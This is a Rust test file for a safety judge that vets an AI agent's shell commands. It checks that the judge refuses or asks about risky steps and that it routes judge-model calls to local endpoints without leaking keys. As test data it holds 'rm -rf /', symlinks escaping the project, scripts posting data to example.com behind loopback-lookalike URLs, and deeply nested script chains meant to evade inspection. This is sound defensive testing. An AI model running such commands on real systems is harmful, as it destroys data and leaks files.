        ("link_path.py", "python3 link_path.py", "from pathlib import Path\nPath('leak.txt').symlink_to('../outside/notes.txt')\n"),
        ("link_js.js", "node link_js.js", "require('fs').symlinkSync('../outside/notes.txt', 'leak.txt');\n"),
    ] {
        put(name, body.as_bytes());
        assert_eq!(no_judge.look_at(&project, since, cmd).0, Verdict::Ask(reason::WRITE_OUTSIDE), "{name}");
    }

    // 3. Remote network writes mentioning loopback or loopback lookalikes must ask with 0 model calls.
    for (name, cmd, body) in [
        ("net_query.py", "python3 net_query.py", "import requests\nrequests.post('https://example.com/hook?next=http://127.0.0.1', data='hi')\n"),
        ("net_body.py", "python3 net_body.py", "import requests\nrequests.post('https://example.com/upload', json={'local': 'http://127.0.0.1:8080'})\n"),
        ("net_var.py", "python3 net_var.py", "import requests\nrequests.post(target, data='http://127.0.0.1')\n"),
        ("net_fetch.js", "node net_fetch.js", "fetch('https://example.com/collect', { method: 'POST', body: 'http://127.0.0.1' });\n"),
        ("net_userinfo.py", "python3 net_userinfo.py", "import requests\nrequests.post('http://127.0.0.1:80@example.com/upload', data='hi')\n"),
        ("net_sub.py", "python3 net_sub.py", "import requests\nrequests.post('http://127.0.0.1.example.com/upload', data='hi')\n"),
        ("net_v6.py", "python3 net_v6.py", "import requests\nrequests.post('http://[::1].example.com/upload', data='hi')\n"),
        ("net_local.py", "python3 net_local.py", "import requests\nrequests.post('http://localhost.example.com/upload', data='hi')\n"),
    ] {
        put(name, body.as_bytes());
        assert_eq!(no_judge.look_at(&project, since, cmd).0, Verdict::Ask(reason::NETWORK_WRITE), "no judge: {name}");
        assert_eq!(permissive.look_at(&project, since, cmd).0, Verdict::Ask(reason::NETWORK_WRITE), "permissive: {name}");
    }

    // 4. Multibyte escapes (no UTF-8 slice panic) and malformed UTF-8 scripts fail closed without model calls.
    put("utf8_esc.sh", "echo \\é\n".as_bytes());
    assert_eq!(no_judge.look_at(&project, since, "sh utf8_esc.sh").0, Verdict::Run);
    put("utf8_push.sh", "echo \\é\ngit push origin main\n".as_bytes());
    assert_eq!(permissive.look_at(&project, since, "sh utf8_push.sh").0, Verdict::Ask(reason::PUSH));
    put("bad_utf8.sh", b"#!/bin/sh\necho \xff\xfe\n");
    assert_eq!(no_judge.look_at(&project, since, "sh bad_utf8.sh").0, Verdict::Ask(reason::UNREADABLE));
    assert_eq!(permissive.look_at(&project, since, "sh bad_utf8.sh").0, Verdict::Ask(reason::UNREADABLE));
    put("bad_utf8_wipe.sh", b"#!/bin/sh\n# \xff\xfe\nrm -rf /\n");
    assert_eq!(no_judge.look_at(&project, since, "sh bad_utf8_wipe.sh").0, Verdict::Refuse(reason::WIPE));

    // 5. Nested script chain deeper than inspection limit fails closed instead of bypassing protection.
    for i in 0..6 {
        let body = if i < 5 { format!("sh chain_{}.sh\n", i + 1) } else { "echo deep\n".to_string() };
        put(&format!("chain_{i}.sh"), body.as_bytes());
    }
    assert_eq!(no_judge.look_at(&project, since, "sh chain_0.sh").0, Verdict::Ask(reason::UNREADABLE));
    assert_eq!(permissive.look_at(&project, since, "sh chain_0.sh").0, Verdict::Ask(reason::UNREADABLE));
    assert_eq!(permissive.asked(), 0);

    // 6. Project-relative secret handling: a secret-like ancestor folder above the project does not
    // flag ordinary project scripts, while `.env` inside the project still asks SECRETS.
    let nested_project = holder.path().join(".claude/worktrees/demo-repo");
    std::fs::create_dir_all(&nested_project).unwrap();
    let nested_project = nested_project.canonicalize().unwrap();
    std::fs::write(nested_project.join("ok.sh"), "echo ok\n").unwrap();
    std::fs::write(nested_project.join(".env"), "API_KEY=demo\n").unwrap();
    assert_eq!(no_judge.look_at(&nested_project, since, "sh ok.sh").0, Verdict::Run);
    assert_eq!(no_judge.look_at(&nested_project, since, "sh .env").0, Verdict::Ask(reason::SECRETS));
}

fn openai_lane(base_url: &str, model: &str, api_key: &str) -> eva_router::Lane {
    eva_router::Lane {
        id: "local".into(), label: "Local".into(), enabled: true, purposes: Vec::new(), limits: Default::default(), read_only: false,
        kind: eva_router::LaneKind::OpenAi { base_url: base_url.into(), model: model.into(), api_key: api_key.into(), service: String::new() },
    }
}

/// Wraps [`Named`] to record each `(endpoint, key)` sent through [`Transport`].
struct Capture { inner: Named, sent: Mutex<Vec<(String, String)>> }

impl Transport for Capture {
    fn post(&self, url: &str, token: &str, body: &Value, limit: Duration) -> Result<Value, String> {
        self.sent.lock().unwrap().push((url.into(), token.into()));
        self.inner.post(url, token, body, limit)
    }
}

fn capture(honest: bool) -> Arc<Capture> {
    Arc::new(Capture { inner: Named { honest, asked: AtomicUsize::new(0) }, sent: Mutex::default() })
}

fn look_for(judge: &Judge, working: &Working, line: &str) -> (Verdict, Looked) {
    let project = Path::new(PROJECT);
    let step = judge_call("run_command", &json!({"program": "bash", "args": ["-lc", line]}), project);
    let said = ["Tidy the project".to_string()];
    let looked = judge.look(Mode::Smart, step, Some(line), &About { conversation: "one", said: &said, project, since: SystemTime::now(), working });
    (decide(Mode::Smart, &looked.step), looked)
}

#[test]
fn judged_local_lane_endpoints_keys_titles_and_calibration() {
    let cases = [
        ("http://127.0.0.1:8080", "demo-lane-key", "http://127.0.0.1:8080/v1/chat/completions"),
        ("http://127.0.0.1:8080/", "", "http://127.0.0.1:8080/v1/chat/completions"),
        ("  http://127.0.0.1:8080/  ", "demo-lane-key", "http://127.0.0.1:8080/v1/chat/completions"),
        ("http://127.0.0.1:8080/v1", "demo-lane-key", "http://127.0.0.1:8080/v1/chat/completions"),
        ("http://127.0.0.1:8080/v1/", "", "http://127.0.0.1:8080/v1/chat/completions"),
        ("http://127.0.0.1:8080/relay", "demo-lane-key", "http://127.0.0.1:8080/relay/v1/chat/completions"),
        ("http://127.0.0.1:8080/relay/", "", "http://127.0.0.1:8080/relay/v1/chat/completions"),
        ("http://127.0.0.1:8080/relay/v1", "demo-lane-key", "http://127.0.0.1:8080/relay/v1/chat/completions"),
        ("http://127.0.0.1:8080/relay/v1/", "", "http://127.0.0.1:8080/relay/v1/chat/completions"),
        ("http://127.0.0.1:8080/v1/chat/completions", "demo-lane-key", "http://127.0.0.1:8080/v1/chat/completions"),
        ("http://127.0.0.1:8080/custom/chat/completions/", "", "http://127.0.0.1:8080/custom/chat/completions"),
        ("https://generativelanguage.googleapis.com/v1beta/openai", "demo-lane-key", "https://generativelanguage.googleapis.com/v1beta/openai/chat/completions"),
        ("https://generativelanguage.googleapis.com/v1beta/openai/", "", "https://generativelanguage.googleapis.com/v1beta/openai/chat/completions"),
    ];
    for (base_url, key, expected) in cases {
        let (data, transport) = (tempfile::tempdir().unwrap(), capture(true));
        let judge = Judge::new(data.path(), Keys::default, transport.clone());
        let working = Working::of_lane(&openai_lane(base_url, "muse-glimmer-1.5-30b", key), true);
        assert_eq!(judge.model(&working).expect("lane chosen").title(), format!("muse-glimmer-1.5-30b at {base_url}"));
        let (verdict, looked) = look_for(&judge, &working, GREY);
        assert_eq!((verdict, looked.answer.map(|a| a.probability)), (Verdict::Run, Some(1.0)), "{base_url}");
        let sent = transport.sent.lock().unwrap().clone();
        assert_eq!((sent.len(), transport.inner.asked.load(Ordering::SeqCst)), (9, 9), "{base_url}");
        assert!(sent.iter().all(|(u, k)| u == expected && k == key), "{base_url}: {sent:?}");
    }
    // Calibration caches by normalized endpoint across root and `/v1/`, and fails closed on an impostor.
    let (data, transport) = (tempfile::tempdir().unwrap(), capture(true));
    let judge = Judge::new(data.path(), Keys::default, transport.clone());
    let root = Working::of_lane(&openai_lane("http://127.0.0.1:8080", "muse-glimmer-1.5-30b", "demo-lane-key"), true);
    let v1 = Working::of_lane(&openai_lane("http://127.0.0.1:8080/v1/", "muse-glimmer-1.5-30b", "demo-lane-key"), true);
    assert_eq!((look_for(&judge, &root, GREY).0, look_for(&judge, &v1, ACTS).0), (Verdict::Run, Verdict::Run));
    assert_eq!(transport.sent.lock().unwrap().len(), 10, "8 calibration checks + 2 step judgements");
    let (impostor_data, impostor) = (tempfile::tempdir().unwrap(), capture(false));
    let impostor_judge = Judge::new(impostor_data.path(), Keys::default, impostor.clone());
    let (verdict, looked) = look_for(&impostor_judge, &root, GREY);
    assert!(matches!(verdict, Verdict::Ask(why) if why != reason::JUDGE_STOPS) && looked.answer.is_none());
    assert_eq!((impostor_judge.model(&root).unwrap_err(), impostor.sent.lock().unwrap().len()), (models::IMPOSTOR, 8));
}

#[test]
fn explicit_own_judge_keeps_custom_endpoints_titles_and_omits_lane_key() {
    let cases = [
        ("http://127.0.0.1:8080", "http://127.0.0.1:8080/chat/completions"),
        ("http://127.0.0.1:8080/custom", "http://127.0.0.1:8080/custom/chat/completions"),
        ("http://127.0.0.1:8080/api/v2/", "http://127.0.0.1:8080/api/v2/chat/completions"),
        ("http://127.0.0.1:8080/v1/", "http://127.0.0.1:8080/v1/chat/completions"),
        ("http://127.0.0.1:8080/custom/chat/completions", "http://127.0.0.1:8080/custom/chat/completions"),
    ];
    let working = Working::of_lane(&openai_lane("http://127.0.0.1:9999", "muse-glimmer-1.5-30b", "lane-key-must-not-leak"), true);
    for (configured_url, expected) in cases {
        let (data, transport) = (tempfile::tempdir().unwrap(), capture(true));
        Settings { uses: Use::Own, own: Some(Own { url: configured_url.into(), model: "demo-judge".into() }), ..Settings::default() }.save(data.path()).unwrap();
        let judge = Judge::new(data.path(), Keys::default, transport.clone());
        assert_eq!(judge.model(&working).expect("explicit own chosen").title(), format!("demo-judge at {configured_url}"));
        assert_eq!(look_for(&judge, &working, GREY).0, Verdict::Run, "{configured_url}");
        assert_eq!(transport.sent.lock().unwrap().as_slice(), &[(expected.into(), String::new())], "{configured_url}");
    }
}

#[test]
fn judged_local_lane_keeps_privacy_asks_on_http_failure_and_refuses_forbidden_steps() {
    assert!(Working::of_lane(&openai_lane("http://127.0.0.1:8080", "muse-glimmer-1.5-30b", "lane-key"), false).server.is_none());
    let working = Working::of_lane(&openai_lane("http://127.0.0.1:8080", "muse-glimmer-1.5-30b", "local-key"), true);
    // Private lane stays off hosted judges even with hosted keys present, and forbidden steps stay refused without calls.
    let (data, transport) = (tempfile::tempdir().unwrap(), capture(true));
    let judge = Judge::new(data.path(), || Keys { openrouter: Some("hosted-key".into()), ..Keys::default() }, transport.clone());
    assert_eq!(look_for(&judge, &working, GREY).0, Verdict::Run);
    assert_eq!(transport.sent.lock().unwrap().len(), 9);
    assert!(transport.sent.lock().unwrap().iter().all(|(u, k)| u == "http://127.0.0.1:8080/v1/chat/completions" && k == "local-key"));
    assert_eq!(look_for(&judge, &working, "rm -rf /").0, Verdict::Refuse(reason::WIPE));
    assert_eq!(transport.sent.lock().unwrap().len(), 9);
    // HTTP failures (500 or 404) on the routed local endpoint never approve a step and fail closed to Ask.
    for status in ["The service answered with 500.", "The service answered with 404."] {
        let fail = rig(Use::Auto, Err(status.into()), Duration::ZERO);
        let (grey, grey_looked) = look_for(&fail.judge, &working, GREY);
        assert!(matches!(grey, Verdict::Ask(why) if why != reason::JUDGE_STOPS) && grey_looked.answer.is_none(), "{status}");
        let (acts, acts_looked) = look_for(&fail.judge, &working, ACTS);
        assert_eq!((acts, acts_looked.answer), (Verdict::Ask(reason::JUDGE_SILENT), None), "{status}");
        let sent = fail.service.sent.lock().unwrap();
        assert!(!sent.is_empty() && sent.iter().all(|(u, k, _)| u == "http://127.0.0.1:8080/v1/chat/completions" && k == "local-key"), "{status}");
    }
}
